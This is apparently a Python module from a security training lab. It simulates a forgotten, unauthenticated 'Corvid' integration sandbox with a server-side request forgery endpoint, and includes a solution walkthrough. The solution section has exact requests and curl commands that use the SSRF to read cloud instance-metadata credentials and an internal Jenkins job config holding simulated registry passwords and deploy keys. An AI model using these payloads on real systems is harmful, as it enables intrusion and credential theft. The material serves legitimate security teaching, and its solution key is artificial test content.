"""Corvid Labs integration sandbox - a test harness nobody turned off."""

import core
from core import esc, html_resp, json_resp, text_resp, now

KEY = "corvid"
NAME = "Corvid Sandbox"
PORT = 8305
THEME = "corvid"
SERVER = "Apache/2.4.29 (Ubuntu)"
TAGLINE = "decommissioned test harness - still fetching URLs"

SOLUTION = {
    "title": "A callback verifier from a retired platform is still listening, still "
             "unauthenticated, and still willing to request any URL it is given.",
    "severity": "high",
    "cwe": "CWE-918 Server-Side Request Forgery",
    "source": "https://hackerone.com/reports/2731133",
    "accounts": [],
    "root_cause":
        "<p>There is no broken check here, which is the point. The harness was written "
        "to help partners debug OAuth callbacks during an integration programme that "
        "was shut down years ago. The platform it belonged to was deprecated; this host "
        "was overlooked. Nothing authenticates, nothing validates, because in a "
        "throwaway sandbox nothing needed to.</p>"
        "<p>The second lesson is about proof. <code>/x/dns-check</code> resolves a name "
        "and shows you the address - so a collaborator hostname produces a DNS "
        "interaction and nothing else. A DNS pingback on its own is not server-side "
        "request forgery and most programmes will close it as informative. You need the "
        "endpoint that actually opens a socket, and on this host that is a different "
        "script with a different parameter name.</p>",
    "code":
        "# apps/corvid.py  ->  handle()\n"
        "if p == \"/x/dns-check\":                 # resolves only - DNS interaction\n"
        "    return json_resp({\"host\": h, \"address\": core.resolve(h, NET)})\n"
        "\n"
        "if p == \"/x/callback-test\":             # opens the socket - HTTP interaction\n"
        "    f = core.vfetch(req.q(\"target\"), NET, timeout=6.0)\n"
        "    return json_resp({\"status\": f.status, \"body_head\": f.body[:2000]})",
    "steps": [
        "You reach this host from subdomain enumeration, not from a link. The index is "
        "a leftover: a heading from a programme that closed, a contact address that "
        "bounces, and a note about decommissioning that never happened.",
        "The index links one utility, <b>DNS check</b>. Feed it your collaborator: "
        "<code>/x/dns-check?host=&lt;id&gt;.oast.pingwire.test</code>. Pingwire (port "
        "8320) shows a <b>DNS</b> row and no HTTP row. This is the moment most people "
        "get wrong - a DNS lookup proves the server resolved a name you chose, not that "
        "it will fetch a URL you chose. Reported on its own it closes as informative.",
        "So look for the endpoint that opens a socket. <code>/x/</code> still has "
        "directory indexing switched on, which lists the rest of the harness - "
        "including <code>callback-test</code>, which is linked from nothing.",
        "Its parameter is <code>target</code>, not <code>host</code> or <code>url</code>. "
        "<code>/x/callback-test?target=http://&lt;id&gt;.oast.pingwire.test/cb</code> "
        "produces a real <b>HTTP</b> row in Pingwire, with the harness user agent. Now "
        "you have an interaction worth writing up.",
        "Turn it inward. The response includes the status code and the head of the body, "
        "so this is a readable SSRF: "
        "<code>?target=http://169.254.169.254/latest/meta-data/</code> for the instance, "
        "and the RFC1918 space for whatever else the sandbox was wired into.",
        "<code>?target=http://ci.corvid.internal:8080/api/json</code> reaches the build "
        "controller the sandbox used to publish to. It answers without credentials and "
        "its job configuration still carries the deploy key and the registry password "
        "for the production account - which is how a forgotten test box becomes a "
        "finding about the live estate.",
    ],
    "requests": [
        ("DNS interaction only - not enough on its own",
         "GET /x/dns-check?host=YOURID.oast.pingwire.test HTTP/1.1\n"
         "Host: 127.0.0.1.nip.io:8305"),
        ("The directory that was never turned off",
         "GET /x/ HTTP/1.1\nHost: 127.0.0.1.nip.io:8305"),
        ("A real HTTP interaction",
         "GET /x/callback-test?target=http://YOURID.oast.pingwire.test/cb HTTP/1.1\n"
         "Host: 127.0.0.1.nip.io:8305"),
        ("Instance metadata",
         "curl -s 'http://127.0.0.1.nip.io:8305/x/callback-test?target="
         "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
         "corvid-sandbox-role'"),
        ("Internal build controller",
         "curl -s 'http://127.0.0.1.nip.io:8305/x/callback-test?target="
         "http://ci.corvid.internal:8080/api/json'\n"
         "curl -s 'http://127.0.0.1.nip.io:8305/x/callback-test?target="
         "http://ci.corvid.internal:8080/job/publish-prod/config.xml'"),
    ],
    "impact":
        "<p>An unauthenticated request-forgery primitive on infrastructure the owner "
        "believed had been switched off, reachable from the internet, with read access "
        "to instance metadata and to a build controller whose job configuration still "
        "contains a production deploy key and registry credentials.</p>"
        "<p>The severity argument is about inventory as much as code. Nobody was going "
        "to patch this host, because nobody knew it was still running.</p>",
    "fix":
        "<p>The patched build is the honest fix for forgotten infrastructure: the "
        "harness returns <code>410 Gone</code> and the utilities are removed. There is "
        "no validation to add to something that should not be answering at all. In the "
        "original report the team's response was exactly this - the surrounding platform "
        "had been deprecated and this resource was missed on the way out.</p>",
}

JOB_CONFIG = """<?xml version='1.1' encoding='UTF-8'?>
<project>
  <description>Publish sandbox artefacts to the shared registry</description>
  <properties>
    <EnvInjectJobProperty>
      <info><propertiesContent>
REGISTRY_URL=registry.corvid.io
REGISTRY_USER=svc-publish
REGISTRY_PASS=Rk8$mQz2-Xd41vNp
DEPLOY_KEY_ID=AKIAEXAMPLE5QW3TKPNXR
DEPLOY_KEY_SECRET=Yq2NfR8xLc0BvJmZ4pKdEy7WsUaH1iOjGn6QtRzX
SLACK_WEBHOOK=https://hooks.slack.com/services/T02/B09/nQ4
      </propertiesContent></info>
    </EnvInjectJobProperty>
  </properties>
  <triggers><hudson.triggers.SCMTrigger><spec>H/5 * * * *</spec></hudson.triggers.SCMTrigger></triggers>
</project>
"""

CI_JSON = ('{"mode":"NORMAL","nodeDescription":"the master Jenkins node",'
           '"nodeName":"","numExecutors":4,"quietingDown":false,'
           '"useSecurity":false,'
           '"jobs":[{"name":"publish-prod","url":"http://ci.corvid.internal:8080/job/publish-prod/","color":"blue"},'
           '{"name":"sandbox-nightly","url":"http://ci.corvid.internal:8080/job/sandbox-nightly/","color":"yellow"},'
           '{"name":"rotate-partner-keys","url":"http://ci.corvid.internal:8080/job/rotate-partner-keys/","color":"blue"}]}')

CREDS = {
    "Code": "Success", "Type": "AWS-HMAC",
    "AccessKeyId": "ASIAEXAMPLE7TKPNXR84L",
    "SecretAccessKey": "Lc0BvJmZ4pKdEy7WsUaH1iOjGn6QtRzXbYq2NfR8",
    "Token": "IQoJb3JpZ2luX2VjEHkaCXVzLWVhc3QtMiJIMEYCIQCm2XvKwRn4pLzT",
    "Expiration": "2026-08-18T12:20:11Z",
}

NET = {
    "hosts": {
        "ci.corvid.internal": "10.90.1.14",
        "registry.corvid.internal": "10.90.1.22",
    },
    "services": {
        "169.254.169.254:80": core.aws_imds("corvid-sandbox-role", CREDS,
                                            "#!/bin/bash\n# sandbox bootstrap (2019)\n", {
            "/latest/meta-data/instance-id": "i-04b1e7c93da250f68",
            "/latest/meta-data/hostname": "ip-10-90-1-40.us-east-2.compute.internal",
            "/latest/meta-data/local-ipv4": "10.90.1.40",
            "/latest/meta-data/ami-id": "ami-0dd1e7a4c9b3f2065",
        }),
        "10.90.1.14:8080": core.static_service({
            "/api/json": CI_JSON,
            "/job/publish-prod/config.xml": (200, "application/xml", JOB_CONFIG),
            "/": "<html><head><title>Dashboard [Jenkins]</title></head>"
                 "<body><h1>Jenkins</h1><p>Welcome to Jenkins!</p></body></html>",
        }, not_found_body="<html><body><h1>Not Found</h1></body></html>"),
        "10.90.1.22:5000": core.static_service({
            "/v2/_catalog": '{"repositories":["corvid/api","corvid/sandbox","corvid/edge"]}',
        }, not_found_body='{"errors":[{"code":"NOT_FOUND"}]}'),
    },
}

UA = "corvid-sandbox-harness/0.9 (integration-programme)"


def seed():
    return {"boot": now()}


HEAD = """<style>
body{max-width:none}
.cv{max-width:760px;margin:0 auto;padding:36px 22px 70px}
.cv h1{font-size:19px;letter-spacing:.02em;margin:0 0 3px}
.cv .rule{border-top:1px solid var(--border);margin:16px 0}
.cv .note{border-left:2px solid #3d5b4e;padding:8px 0 8px 12px;color:var(--muted);
 font-size:12.5px;margin:0 0 16px}
.cv a{color:#00d38a}
.cv .u{margin:0 0 14px}
.cv .u b{color:var(--text)}
.cv input{background:#0b0f0d;border:1px solid var(--border);color:var(--text);
 padding:6px 9px;font-family:inherit;font-size:12.5px;width:340px;max-width:100%}
.cv button{background:#00d38a;color:#04120c;border:none;padding:6px 13px;
 font-family:inherit;font-size:12.5px;font-weight:700;cursor:pointer}
.cv pre{background:#0b0f0d;border:1px solid var(--border);padding:11px 13px;
 font-size:12px;max-height:340px;overflow:auto}
.idx{font-family:inherit;font-size:13px}
.idx td{padding:2px 18px 2px 0;border:none}
</style>"""


def _page(inner, title):
    return html_resp(core.page(_M, title, "<div class=\"cv\">" + inner + "</div>", HEAD))


def handle(req):
    p = req.path

    if p in ("/x/dns-check", "/x/callback-test") and core.fixed(KEY):
        return json_resp({"error": "gone",
                          "message": "The Corvid integration sandbox was decommissioned. "
                                     "Contact platform-eng for the replacement service."},
                         410)

    if p == "/x/dns-check":
        h = (req.q("host") or "").strip()
        if not h:
            return json_resp({"error": "host parameter required"}, 400)
        try:
            addr = core.resolve(h, NET)
        except core.DNSError as e:
            return json_resp({"host": h, "resolved": False, "error": str(e)}, 502)
        return json_resp({"host": h, "resolved": True, "address": addr,
                          "note": "resolution only; no connection is made"})

    if p == "/x/callback-test":
        t = (req.q("target") or "").strip()
        if not t:
            return json_resp({"error": "target parameter required"}, 400)
        f = core.vfetch(t, NET, timeout=6.0, source=NAME,
                        headers={"user-agent": UA, "accept": "*/*"})
        if f.error:
            return json_resp({"target": t, "reachable": False, "error": f.error,
                              "detail": f.detail, "resolved": f.ip,
                              "elapsed_ms": int(f.elapsed * 1000)}, 502)
        return json_resp({"target": t, "reachable": True, "status": f.status,
                          "resolved": f.ip, "content_type": f.ctype,
                          "bytes": len(f.body), "elapsed_ms": int(f.elapsed * 1000),
                          "body_head": f.body[:2000]})

    if p == "/x/" or p == "/x":
        rows = [("callback-test", "GET target=&lt;url&gt;", "12 Mar 2019 14:02"),
                ("dns-check", "GET host=&lt;name&gt;", "12 Mar 2019 14:02"),
                ("echo-headers", "GET", "09 Jan 2019 11:41"),
                ("jwt-decode", "POST token=&lt;jwt&gt;", "22 Feb 2019 16:18"),
                ("README.txt", "-", "08 Jan 2019 09:30")]
        body = "".join("<tr><td><a href=\"/x/" + n + "\">" + n + "</a></td>"
                       "<td class=\"small\">" + u + "</td>"
                       "<td class=\"small\">" + d + "</td></tr>" for n, u, d in rows)
        inner = ("<h1>Index of /x</h1><div class=\"rule\"></div>"
                 "<table class=\"idx\"><tr><td><a href=\"/\">Parent Directory</a></td>"
                 "<td></td><td></td></tr>" + body + "</table>"
                 "<div class=\"rule\"></div>"
                 "<div class=\"tiny\">Apache/2.4.29 (Ubuntu) Server at "
                 "sandbox.corvidlabs.dev Port 80</div>")
        return _page(inner, "Index of /x")

    if p == "/x/README.txt":
        return text_resp(
            "Corvid integration sandbox\n"
            "==========================\n\n"
            "Utilities for partners integrating against the Corvid platform.\n"
            "Not for production use. No data here is retained.\n\n"
            "  callback-test   verify that your OAuth redirect endpoint answers\n"
            "  dns-check       confirm your hostname resolves from our side\n"
            "  echo-headers    show the headers we receive from you\n"
            "  jwt-decode      decode (not verify) an assertion\n\n"
            "Questions: integrations@corvidlabs.dev\n")

    if p == "/x/echo-headers":
        return json_resp({k: v for k, v in sorted(req.headers.items())})

    if p == "/x/jwt-decode":
        return json_resp({"error": "this utility was removed"}, 501)

    if p == "/":
        inner = ("<h1>Corvid Labs &mdash; integration sandbox</h1>"
                 "<div class=\"small\">sandbox.corvidlabs.dev</div>"
                 "<div class=\"rule\"></div>"
                 "<div class=\"note\">This environment supports the 2018/19 partner "
                 "integration programme. It holds no customer data and is scheduled for "
                 "decommission at the end of the programme.</div>"
                 "<div class=\"u\"><b>DNS check</b><br>"
                 "<span class=\"small\">Confirm that a hostname you have registered "
                 "resolves correctly from our network.</span><br><br>"
                 "<form action=\"/x/dns-check\"><input name=\"host\" "
                 "placeholder=\"partner.example.com\"> <button>Check</button></form>"
                 "</div>"
                 "<div class=\"rule\"></div>"
                 "<div class=\"tiny\">Programme contact: integrations@corvidlabs.dev "
                 "&middot; Corvid Labs Ltd, registered in England 07741220</div>")
        return _page(inner, "Corvid Labs integration sandbox")

    return None


class _M:
    KEY = KEY
    NAME = NAME
    THEME = THEME
    PORT = PORT
